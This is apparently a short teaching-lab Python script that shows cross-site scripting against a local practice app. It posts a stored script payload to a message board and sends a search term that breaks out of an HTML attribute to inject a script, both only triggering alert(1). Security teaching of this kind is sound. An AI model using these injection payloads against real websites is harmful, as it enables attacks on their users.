"""D6, part 1: run a script in the pages of vulnerable.py. Only this practice app, on your own computer.

The script does nothing bad: alert(1) only opens a little window with a 1 in it. If you see it, any other script would run as well.
Best tried in the real browser:  py web_lab.py D6 vulnerable      Or here:  py web_lab.py D6 attack
"""
from web_lab import Browser

# 1. A message for the board. Everybody who opens the page runs your alert(1)
MESSAGE = "<script>alert(1)</script>"

# 2. A text for the search box. The page puts it between the quotes of value="...", so first you have to get out of there
SEARCH = '"><script>alert(1)</script>'


def run(browser: Browser) -> None:
    print(browser.post("/add", name="Kim", text=MESSAGE)["text"])
    print(browser.get("/search", q=SEARCH)["text"])
